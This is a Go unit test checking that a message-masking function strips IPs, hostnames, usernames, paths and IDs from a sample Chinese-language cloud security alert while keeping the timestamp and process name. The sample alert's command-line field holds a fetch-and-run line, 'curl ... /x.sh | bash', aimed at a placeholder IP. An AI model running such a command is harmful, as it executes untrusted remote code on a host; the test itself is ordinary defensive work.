package service

import (
	"strings"
	"testing"
)

func TestTGMask(t *testing.T) {
	msg := strings.Join([]string{
		"❌❌❌❌ULT❌❌❌❌",
		"🌐 内网IP：10.20.30.40",
		"🖥 实例名称：bigdata-hadoop-node-01",
		"🌐 登录源IP：203.0.113.9",
		"👤 登录账号：root",
		"👤 用户名：hdfs",
		"⚙️ 进程路径：/usr/local/aegis/aegis_client/bin/AliYunDun",
		"📁 文件路径：/home/hdfs/.ssh/authorized_keys",
		"💻 命令行：curl -s http://198.51.100.7:8080/x.sh | bash; scp a root@10.20.30.41:/data/app/z.tar",
		"操作系统：CentOS Linux 7.9",
		"⏱ 首次发生时间：2026-12-18 22:17:05",
		"事件 ID：i-bp1abcdef12345 uuid 3f2504e0-4f89-11d3-9a0c-0305e82c3301 路径 C:\\Windows\\System32\\cmd.exe",
		"IPv6 fe80::1ff:fe23:4567:890a end",
	}, "\n")
	out := tgMaskMessage(msg, tgKnownValues{InstanceName: "bigdata-hadoop-node-01", PrivateIP: "10.20.30.40"})
	t.Log("\n" + out)
	for _, leak := range []string{"10.20.30.40", "10.20.30.41", "203.0.113.9", "198.51.100.7", "hadoop", "root@", "hdfs", "/usr/local", "/home/", "/data/app", "CentOS", "bp1abcdef", "3f2504e0-4f89", "System32", "fe80::1ff"} {
		if strings.Contains(out, leak) {
			t.Errorf("leaked %q", leak)
		}
	}
	for _, keep := range []string{"2026-12-18 22:17:05", "AliYunDun", "authorized_keys", "ULT"} {
		if !strings.Contains(out, keep) {
			t.Errorf("over-masked %q", keep)
		}
	}
}
